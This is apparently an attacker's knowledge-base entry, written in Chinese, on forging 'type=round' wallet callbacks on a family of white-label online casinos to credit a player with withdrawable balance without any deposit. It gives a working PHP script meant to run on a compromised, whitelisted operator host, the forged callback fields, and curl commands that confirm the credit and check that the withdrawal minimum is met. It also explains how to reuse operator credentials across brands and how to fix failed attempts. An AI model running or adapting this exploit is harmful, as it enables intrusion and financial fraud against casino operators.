# 白标赌场钱包回调：伪造自包含 round 净额 → 零充值注资（credit-without-payment）

适用：BigBang/Inout 系白标（平台侧 Next.js/Caddy `/api/v1` 钱包 + 游戏侧 Laravel `VanguardLTE` 门户）。
同一套 operator 凭据可跨该族白标复用，换 brand 段与 endpoint 即可。

## 1. 根因与调用链

```
游戏侧 Laravel（operator）                        平台侧（brand 主站）
Api::changeBalance(shop, user_token, amount,       POST /api/callbacks/v1/<brand>/<path_token>/balance
   game, category, txid, ?, true, $round)   --->   验三层 HMAC（operator keygen）
                                                  └─ 按 body.amount 改钱包，回 {"status":"ok","balance":"..."}
```

- 鉴权是「operator keygen + 三层 HMAC」：body 内 `signature=HMAC-SHA256(keygen, username.amount.game.game_category.transaction_id)`，头部 `X-Body-Signature=HMAC(raw body)`、`X-Timestamp`、`X-Nonce`、`X-Signature`。
- 通过鉴权后**没有业务侧校验**：不查该玩家是否有充值、不查该 `round_id` 是否真有一笔先前 `bet`。
- `type=round` 是「自包含整局结算」语义：一次回调同时给出 `bet_amount` / `win_amount` / `round_end`，平台直接以 `amount`（净额）入账。
- `type=win` 则是「补单」语义：正额必须挂到已存在的同 `round_id` bet 交易上；没有先前 bet 时 **HTTP 200 但余额不变**（静默忽略），这是历史结论「零余额正额被忽略」的真正原因。

> 签名规范未逐字逆出（尤其 `X-Signature` 的规范化串）。**复现时不要手搓请求**，用 operator 侧官方 helper 生成即可（见 2.1），避免在签名细节上耗预算。

## 2. 复现步骤

### 2.1 在受控 operator 主机上调官方 helper（推荐）

在游戏侧主机（已 root、且其出口 IP 在回调白名单内）落一个 PHP 脚本：

```php
<?php
// 路径按目标实际部署调整
require '/www/wwwroot/<brand>/vendor/autoload.php';
$app = require_once '/www/wwwroot/<brand>/bootstrap/app.php';
$app->make(Illuminate\Contracts\Console\Kernel::class)->bootstrap();

$shopId    = 1482;                       // w_apis 行的 shop id
$userToken = '<PLAYER_OPERATOR_TOKEN>';  // 目标玩家的 operator user_token
$amount    = 25.00;                      // 希望注入的净额
$tx        = 'tx-' . time();             // 唯一，可重复用不同值累加

$round = [
    'round_id'   => $tx,
    'type'       => 'round',             // 关键：不是 win
    'round_end'  => true,
    'bet_amount' => 20.00,               // 自包含整局：同时给 bet/win
    'win_amount' => 45.00,
];

$ret = VanguardLTE\Services\Api\Api::changeBalance(
    $shopId, $userToken, $amount,
    'GravityPlinko', 'Iconic21',
    $tx, 0, true, $round
);
var_dump($ret);   // 成功时是 string "<新余额>"，如 "28.35"
```

执行：`php /tmp/change_round.php`
判据：`RET=string(5) "28.35"`，同时主站回调返回 `{"status":"ok","balance":"28.35"}`。

### 2.2 手工构造时的 body 字段（供逆向/对照）

```
POST https://<PLATFORM>/api/callbacks/v1/<brand>/<path_token>/balance
Content-Type: application/json

username=<operator_username>
amount=25
game=GravityPlinko
game_category=Iconic21
transaction_id=tx-<ts>
signature=<HMAC-SHA256(keygen, username.amount.game.game_category.transaction_id)>
round_id=tx-<ts>
type=round
round_end=true
game_id=?  provider_id=?
bet_amount=20  win_amount=45
```
头部：`X-Body-Signature` / `X-Timestamp` / `X-Nonce` / `X-Signature`。

### 2.3 回读平台钱包（证明真的入账，而不是只看了回调 200）

```bash
# 登录拿 Cookie（需带 Origin/Referer）
curl -sk -c jar.txt -X POST 'https://<PLATFORM>/api/v1/auth/login' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<PLATFORM>' -H 'Referer: https://<PLATFORM>/' \
  -d '{"identifier":"<TEST_PLAYER>","password":"<REDACTED>"}'

curl -sk -b jar.txt 'https://<PLATFORM>/api/v1/wallet/balances'
# {"currency":"USD","real":"28.35","bonus":"0.00","withdrawable":"28.35","activeMode":"real",...}

curl -sk -b jar.txt 'https://<PLATFORM>/api/v1/auth/session' | grep -o '"hasDeposited":[a-z]*'
# "hasDeposited":false  ← 全程零充值
```

### 2.4 只读校验提现门槛

用同目标出金方法论条目（kb id=1142「双钱包分离判定 + quote→request dry-run」）的 withdraw quote：
本靶返回 `status=ok`、`netUsd=14.83`，说明 20 USD 最低提现门槛已被注入余额满足。
**只做 quote，不发 request。**

## 3. 判据 / 对照矩阵（判定"入账来自回调净额"）

| 回调动作 | body 关键字段 | 主站返回 | 回读 balance |
|---|---|---|---|
| round | amount=0.01, bet=20, win=20.01 | ok | 0.00 → 1.01 |
| round | amount=1.00 | ok | 1.00 |
| round | amount=2.34 | ok | 3.35 |
| round | amount=25.00, bet=20, win=45 | ok, balance=28.35 | 28.35 |
| win | bet=10 / win=11, amount=1 | 200 | **不变** |
| win | bet=0 / win=1, amount=1 | 200 | **不变** |
| win | bet=10 / win=11, amount=11 | 200 | **不变** |
| win | bet=1 / win=2, amount=2.34 | 200 | **不变** |

基线 updatedAt 与入账后的 updatedAt 必须不同；`hasDeposited` 保持 false。

## 4. 失败常见原因

- **余额不变但 HTTP 200**：用了 `type=win`。无同 `round_id` 先前 bet 时被静默忽略；改用 `type=round` + `round_end=true` + 同时给 `bet_amount/win_amount`。
- **签名/鉴权失败**：`keygen` 与 `balance_change_endpoint` 不是同一 `w_apis` 行；或用了别家 brand 的 endpoint。
- **连不上/403**：回调由平台校验源 IP，必须从白名单内的 operator 主机发起，不能用本机直连。
- **入账到了别人/新号**：`username`（operator 用户名）与 `user_token` 必须是同一玩家对；`user_token` 可先经 `/api/v1/games/<provider>/<slug>/launch` 取得。
- **入账成功但不可提**：区分 `real` / `bonus` / `withdrawable`；`activeMode` 需为 `real`（本链默认 real），且需过最低提现额（本靶 20 USD）。
- **shop 不匹配**：`changeBalance` 第一个参数是 shop id，错值会路由到别的租户 endpoint 或直接失败。
- **重复使用同一 transaction_id**：可能被去重/幂等拦住；每次换 `tx-<ts>`（实测不同 tx 逐笔累加）。

## 5. 边界（如实记录）

- 本条证明的是**站内可提现余额**被真实注入（0.00 → 28.35，`hasDeposited=false`，quote 门槛通过）。
- 未创建提现请求、未跟进外部下发，**没有移动任何外部资金**；"到账"（pay-out landed）未验证，不可写成已成功出金。
- 需要 operator 侧 `keygen` 与白名单源 IP，属于"已控游戏侧主机"前提下成立，不是纯匿名远程漏洞。
